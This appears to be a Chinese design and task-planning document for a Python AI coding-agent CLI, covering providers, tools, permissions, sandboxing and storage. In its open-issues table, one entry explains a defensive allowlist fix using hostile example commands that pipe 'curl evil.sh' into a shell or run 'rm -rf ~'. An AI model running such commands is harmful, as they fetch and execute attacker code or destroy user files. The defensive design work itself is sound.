| **T02** | **LLM 接入层：SSE + Provider（MVP 单家 Anthropic）+ 配置/Key 管理** | `packages/core/src/delta_agent_core/llm/{provider,sse,toolcall_accum}.py`、`llm/providers/anthropic.py`、`llm/providers/openai_compat.py`(占位+通用实现)、`llm/providers/__init__.py`、`providers/{registry,keystore}.py`、`tests/unit/llm/`（respx 自录厂商 SSE 分片用例） | T01 | httpx-sse 流式封装 + 断流重试；ToolCallAccumulator 分片累积解析（含坏 JSON 宽松修复，respx SSE 分片回放断言）；Anthropic Provider 全量 + OpenAI 兼容实现框架；ProviderRegistry CRUD/启停排序/连通性测试；KeyStore（keyring 优先 + 随机 master key `~/.delta-py/secret.key` + AES-256-GCM 文件，K7 v1.1 简化：不做 TS 版密文互操作）→ **P0-04（MVP 部分）、P0-05、P0-06** | P0 |
| **T03** | **工具体系 + 权限三档 + 路径沙箱** | `packages/core/src/delta_agent_core/tools/{base,registry,permissions,sandbox}.py`、`tools/builtin/{read_file,write_file,edit_file,list_dir,glob_search,grep_search,run_command,run_tests,web_fetch,todo_write,ask_user}.py`、`tools/builtin/__init__.py`、`tests/unit/tools/`（含逃逸用例 `../`、软链接、绝对路径） | T01（可与 T02 并行） | AgentTool 抽象 + ToolContext；ToolRegistry 并行执行（write 按文件互斥、run_command Semaphore≤2——P0-09 机制在 M1 先落地骨架）；TOOL_CAPABILITY 三档 + PermissionGateway（确认流事件协议，CLI/Web 共用）；PathSandbox（resolve+realpath）；MVP **11 个内置工具** → **P0-07、P0-15、P0-16、P0-09（机制）** | P0 |
| **T04** | **ReAct 引擎 + 预算/压缩 + 提示词组装** | `packages/core/src/delta_agent_core/engine/{hub,react,mode_prompt}.py`、`context/{budget,compressor,token_est}.py`、`prompts/{assembler,layers,overrides}.py`、`tests/unit/engine/`、`tests/unit/context/`、`tests/unit/prompts/` | T02、T03 | ReactEngine 主循环（Thought→Action→Observation、轮前预算检查、异常自愈重试上限可配）；BudgetManager（200k tok/¥5 会话级）；ContextCompressor（80%/55%/保 6 轮、原始消息永不删除）；PromptAssembler L1–L7 + 静态 hash 缓存 + 三级覆盖（Identity locked）+ 模式段追加机制；EngineHub 骨架（M1 仅 react 一路，预留四路分派契约）→ **P0-01、P0-02、P0-03、P0-12、P0-13** | P0 |
| **T05** | **CLI 入口 + 会话持久化 + M1 集成验收** | `packages/cli/src/delta_agent_cli/{main,repl,confirm_card,headless}.py`、`cli/commands/{chat,resume,models}.py`、`cli/ui/renderer.py`、`packages/core/src/delta_agent_core/session/{db,migrations,store}.py`、`session/service.py`、`tests/unit/session/`、`tests/e2e/cli/`、`README.md` | T04 | Typer 入口 + `delta-py chat/resume/models`；REPL（Rich 流式渲染 + 斜杠命令骨架）；Rich 确认卡接通 PermissionGateway；aiosqlite + WAL + MigrationRunner（PRAGMA user_version）+ projects/sessions/messages/compactions/usage 五表 + 软删除；SessionService（open/send/resume）；headless `--json` 骨架；CLI E2E 冒烟 = **M1-Py 验收** → **P0-14（核心表）、P0-17（pipx/uvx 安装验证）、P1-06（骨架）** | P0 |
| **T06** | **（M2-Py 粗粒度）多 Provider 补全 + MCP + 并行工具完备** | `llm/providers/openai_compat.py`（DeepSeek/Qwen 参数化）、`providers/registry.py` 补测、`mcp/{manager,bridge}.py`、`tests/unit/llm/`（openai/deepseek/qwen SSE 分片用例）、`tools/registry.py` 并行完备化 | T05 | 4 家 Provider 全量交付 + 各自 SSE 分片回放用例；MCP 官方 SDK 接入（stdio + SSE、`mcp add/list/remove`、mcp__* 桥接、重连×3/摘除）；并行执行完备（多 call 并行 + 互斥 + 上限全量测试）→ **P0-04/05（完成）、P0-08、P0-09（完成）** | P0 |
| **T07** | **（M3-Py 粗粒度）Plan-Execute + Multi-Agent + 存储完备** | `engine/{plan_execute,multi_agent}.py`、`engine/mode_prompt.py` 补全、`session/tasks.py`（PlanTaskStore）、`session/{store,migrations}.py` 扩展表、`server/hub.py`（SessionHub 收口） | T06 | Planner DAG + 拓扑分层并行；Multi-Agent 编排器/Worker Pool 竞争领取/检查者闭环；tasks 表 + 状态机（glossary §3，与 worker_tasks 禁合并红线遵守）；提示词 hash 缓存全量生效 → **P0-10、P0-11、P0-14（完成）** | P0 |
| **T08** | **（M4-Py 批次，粗粒度）Web 控制台 + headless/SDK + 记忆/Skills/检索/回放 + 其余 P1 按需** | `packages/host/src/delta_agent_host/{app,sse,static}.py`、`web/`（复用 Vue 产物或独立包，K5 拍板后定）、`cli/headless.py` 完整退出码协议、`packages/core/server/` 只读 API、`memory/{l1,l2,l3}.py` + `save_memory/recall_memory` 工具、`skills/{loader,layered}.py` + `load_skill/unload_skill` 工具、`session/search.py`（FTS5 + 向量降级）、`cli/commands/replay.py`，以及其余 P1 功能对应新增模块（`sandbox/container.py`、`changes/`、`hooks/`、`usage/report.py`、`cron/`、`tui/`…） | T07 | FastAPI host（127.0.0.1）+ sse-starlette AgentEvent 推送 + Vue 静态托管；headless `--json` 退出码 0–5 全协议、核心内核不触 stdio 可作 SDK；三层记忆（去重→配额→淘汰 + 召回评分）；Skills 三层覆盖 + 两阶段加载；FTS5 全文 + 语义混合检索（embedding 不可用降级）；时间线回放；PRD P1-07~P1-24 其余项按用户拍板排期分批实施，每个功能开工前出单功能 mini-design（对齐 TS 版 prd-f*/design-f*）→ **P1-01~P1-24（按批次）** | P1 |

> P2（Electron 形态、插件市场、自动更新、外部 Agent、远程同步、团队协作、插件系统）超出本次分解粒度，待 M4 后按需规划。

## 7. 共享知识（跨文件/跨任务约定）

1. **事件模型**：`AgentEvent` / `StreamEvent` 字段名与语义**与 TS 版逐一对应**（TS `packages/shared/src/index.ts`），pydantic 序列化用 `model_dump(by_alias=True)`；CLI、host、引擎三方消费同一模型，禁止私加事件类型——新增先回写本文档与 TS 版对照。
2. **错误处理**：`DeltaError` 基类 + `ProviderError` / `ToolError` / `SandboxError` / `BudgetExceededError` / `StorageError` 分层；工具失败不抛出中断主循环，而是作为 Observation 回喂（对齐 TS 版自愈策略 §2.3）；CLI 退出码 0–5 协议定义在 `shared/errors.py`（0 成功 / 其余语义对齐 TS 版 F-29，**待确认 N6**）。
3. **配置目录约定**（`shared/config.py` 单一来源；**v1.1 起与 TS 版不互通**——2026-12-07 用户拍板）：
   - 用户级 `~/.delta-py/`：`models.json`、`mcp.json`、`cron.json`、`agent.db`（独立 DB，K6）、`secret.key`（Key 加密 master key，0600）、`plugin-trust.json`（远期）
   - 项目级 `<root>/.delta-py/`：`agent.md`、`mcp.json`、`skills/`、`models.json`（Provider 覆盖）
   - **隔离红线**：Python 版任何代码路径不得读/写 TS 版的 `~/.delta/` 与项目级 `.delta/`；文件格式沿用 TS 版相同结构（便于对照文档与人工迁移），但两版目录互不感知、互不读写
   - 覆盖顺序：内置 < 项目级 `.delta-py/` < 会话级；Identity 层 locked。
4. **命名约定**：模块/变量 snake_case；包名 `delta_agent_*`；内置工具名与 TS 版**逐一相同**（`read_file`…`ask_user`，snake_case 已一致）；MCP 桥接工具名 `mcp__<server>__<tool>`；事件 type 用 snake_case 字符串字面量。
5. **存储约定**：SQLite 开启 WAL；migration 用 `PRAGMA user_version` 单调递增，每个迁移一个编号函数（DDL 可直接翻译 TS 版 `migrations.ts`）；软删除统一 `deleted_at` 字段；原始消息**永不删除**（压缩只加 compactions 记录）。
6. **测试约定**：
   - **Fake Provider 机制（跨语言对齐核心手段，已核实 TS 版口径）**：TS 版**无**录制的厂商 SSE fixture，E2E 走 `DELTA_FAKE_PROVIDER` 环境变量注入的脚本化假 Provider（`e2e/cli/e2e-cli.mjs`），取值 `scripted`（脚本化剧情）/ `error`（报错路径）/ `burn`（预算烧耗）/ 空（无 Provider），配合隔离 HOME（HOME/USERPROFILE 指向临时目录）实现零网络零密钥。Python 版实现**同名环境变量与相同取值语义**，自带 scripted 剧情定义（`tests/fixtures/`）；跨语言复用的是「场景语义与断言口径」，不是 fixture 数据文件
   - 单测层厂商 SSE 分片：respx 自录分片用例（含乱序/截断/坏 JSON），沉淀于 `tests/fixtures/`
   - 引擎测试：Mock LLM 脚本化响应（正常/工具失败/死循环/预算耗尽）+ 事件流快照断言
   - 沙箱测试：`../`、软链接、绝对路径逃逸用例必须全拒绝
   - CI：macos + windows matrix 双平台跑同一套单测与 CLI 冒烟（对齐 TS 版 §9）
7. **异步约定**：全链路 asyncio（K1）；工具 `execute` 为 async；禁止在 core 内启动新事件循环；CLI/host 各自拥有唯一入口 `asyncio.run`；取消传播用 `asyncio.Event`/`Task.cancel`（对齐 TS AbortSignal 语义）。
8. **文档约定**：术语与 TS 版 `architecture-glossary.md` 对齐（EngineMode、tasks/worker_tasks 禁合并、19 工具口径等）；每个新模块文档需标注「本模块的 X 指的是…不是…」锚点注释格式。

## 8. 待明确事项（需用户拍板）

### 继承自 PRD 的（推荐值见 §1.3，不重复理由）

| # | 问题 | 推荐默认 |
|---|------|----------|
| Q1 | 与 TS 版长期关系（并行/替代/SDK 定位） | 双轨并行，功能子集先行 |
| Q2 | DB/配置目录是否与 TS 版共用？ | **已拍板（2026-12-07）：配置文件与 TS 版不互通** → 完全隔离：`~/.delta-py/` + `agent.db`，配置文件与 TS 版不互通（K6 v1.1） |
| Q3 | Web 控制台策略 | 复用 TS 版 Vue 产物 + Python 后端（K5），P1-01 拍板 |
| Q4 | 最低 Python 版本 | ≥ 3.11 |
| Q5 | uv + workspace | 采纳 |
| Q6 | 包名/命令名 | `delta-agent-py` / `delta-py` |
| Q7 | MVP 是否含 Plan/Multi-Agent | 不含，M3-Py 交付（K9） |
| Q8 | 异步模型 | 全异步 asyncio 内核（K1） |

### 新发现（架构层面）

| # | 问题 | 说明 / 推荐假设 |
|---|------|----------------|
| N1 | ~~TS 版 Key 加密兼容~~ **已关闭（v1.1，2026-12-07 用户拍板配置不互通）** | 原需求「双向兼容 TS 版密文」随配置不互通而取消。TS 版 `keychain.ts` 的 scrypt 派生、platformMachineId 收集、legacy secret 遍历等细节**不再需要实现**（仅留档备查）。Python 版采用简化方案（K7 v1.1）：首次运行生成 32 字节随机 master key 存 `~/.delta-py/secret.key`（0600）+ AES-256-GCM（密文格式 `enc:v1:<iv>:<tag>:<data>`），keyring 可用时优先。副作用：TS 版已配置的 API Key 不会自动迁移，用户首次使用 Python 版需重新录入（见新风险「双版本并存混淆」，PRD v0.2 已同步） |
| N2 | **ripgrep 分发方式** | 候选：a) 随 wheel 打包各平台二进制（wheel 体积↑，做法类似 TS 版 @vscode/ripgrep）；b) 运行时探测系统 ripgrep + 缺失时 Python 纯实现兜底（推荐，零分发负担）；c) 仅要求用户自装。**推荐 b** |
| N3 | **MVP 11 工具清单** **已确认（team-lead 核对 glossary §15）** | 按 19 个现行工具减去后续里程碑加入的 8 个（load_skill/unload_skill/save_memory/recall_memory/task/task_output/dispatch_task/task_status），MVP 11 = `read_file` `write_file` `edit_file` `list_dir` `glob_search` `grep_search` `run_command` `run_tests` `web_fetch` `todo_write` `ask_user`（与架构师反推清单一致） |
| N4 | **migration DDL 是否直接翻译 TS 版** | 独立 DB（K6）下无兼容包袱；推荐直接翻译 TS 版 `migrations.ts` 的 SQL 保证表结构可比对，编号从 1 重新起。请确认 |
| N5 | **headless 退出码 0–5 各值的精确语义** | TS 版 F-29 协议细节未在本次查阅范围，实施 P1-06/T05 骨架前需对照 `prd-f29`。骨架期仅占位 0/1 |
| N6 | **Windows 支持优先级** | PRD P0-17 要求跨平台；CI matrix 已含 windows，但 M1 验收建议以 macOS 为主、Windows 为 CI 门禁（不阻塞发布）。请确认 |
| N7 | **Provider 连通性测试的探测方式** | TS 版为「列模型 + 1-token 探测」（technical-design §3.4）；各家 `/models` 端点差异大，Qwen/DeepSeek 兼容实现细节实施时再核验。默认沿用同策略 |
| N8 | **`web/` 包形态**（依赖 K5） | 若确认复用 Vue 产物：`packages/web` 退化为 `assets/` 目录 + 同步脚本；若重写则恢复为 Vue 工程。T08 开工前拍板 |
| N9 | ~~SSE fixture 在 TS 版仓库的确切路径~~ **已核实（team-lead 于 TS 版源码确认）** | TS 版**没有**录制的厂商 SSE fixture；E2E 走 `DELTA_FAKE_PROVIDER` 注入的脚本化假 Provider（`e2e/cli/e2e-cli.mjs`，取值 scripted/error/burn/空）+ 隔离 HOME，零网络零密钥。已按此修订共享知识 §7-6 与 T01/T02/T06 任务描述：Python 版实现同名环境变量与相同取值语义，自带 scripted 剧情定义；跨语言复用的是场景语义与断言口径 |
| N10 | **T03 评审拍板（2026-12-07）：`command_allowlist` 有意偏离 TS 口径——复合命令防御** | TS 版 `isWhitelistedCommand` 只看 `split(/\s+/)` 首 token，`npm test; curl evil.sh | sh`、`npm test && rm -rf ~`、``npm run $(curl evil.sh)`` 等复合/替换形态会被首 token 误放行（yolo 武装下不经确认执行）。属「TS 有缺陷但 Python 不等价重写」（对齐冲突，按评审指南 §6 回写拍板）：Python 版在白名单判定前先拒绝 shell 元字符（`;` `&&` `\|\|` `\|` 换行 反引号 `$(`），命中即不放行（宁可多一次确认）。副作用：TS 版常见的 `export PATH=…; pnpm test` 形态在 yolo 档也需确认（单命令 + 纯赋值前缀如 `FOO=bar npm test` 仍直接放行）。`first_command_token` 的 export/赋值剥离逻辑保留（token 提取口径仍与 TS 一致） |
| N11 | **`web_fetch` DNS rebinding TOCTOU 为已知限制（与 TS 同款）** | `assert_public_url` 只做「校验时」解析，真实请求由 httpx 二次解析，理论存在校验/请求窗口内 DNS 变换的 rebinding 风险。完整防护需 pinned-IP connect（按已解析 IP 固定连接），不在 M1 范围；后续里程碑以 pinned-IP transport 收口 |
| N12 | **T04 评审拍板（2026-12-07）：引擎自愈重试的帧序契约——已流出内容帧则不重试** | 厂商 SSE 层「已产出帧后不重试」契约（sse.ts 对齐）只覆盖连接类错误；Provider 归一化层的 `retriable=True` error 事件可在流中任意位置出现（如厂商 error 帧、流中断）。若引擎在已渲染半截 text/thinking 后无感重试，UI 会出现内容重复。Python 版 ReactEngine 口径：本轮已流出任何 text/thinking 帧后不再自动重试，error 原样上抛终止（与 SSE 层同一原则在引擎层延续）；未流出任何帧时才自愈重试（上限 `heal_retries`）。错误/取消路径已收到的 usage 事件同样入账（宁可多记不少记）。TS 版 ReActLoop 对此帧序未作区分（TS 口径未逐行核实），属防御性收紧，后续对照 TS 源码时复核 |
| N13 | **T04 评审拍板（2026-12-07）：BudgetManager 生命周期 = 会话级** | §6 T04 行「200k tok/¥5 会话级」为唯一口径：BudgetManager 由调用方（T05 SessionService）按会话新建并注入引擎，引擎实例跨 run 复用时用量持续累加属预期语义，会话结束随会话丢弃。「单 run 配额」口径废弃；若未来需要单 run 上限，在 RunContext 增字段而非复用本类 |

---

## 附：任务依赖图

```mermaid
graph TD
    T01[T01 基础设施+shared] --> T02[T02 LLM接入层]
    T01 --> T03[T03 工具+权限+沙箱]
    T02 --> T04[T04 ReAct引擎+预算/压缩+提示词]
    T03 --> T04
    T04 --> T05[T05 CLI+会话存储+M1验收]
    T05 --> T06[T06 M2: 多Provider+MCP+并行]
    T06 --> T07[T07 M3: Plan/Multi-Agent+存储完备]
    T07 --> T08[T08 M4批次: Web+headless+记忆/Skills/检索+其余P1]
```
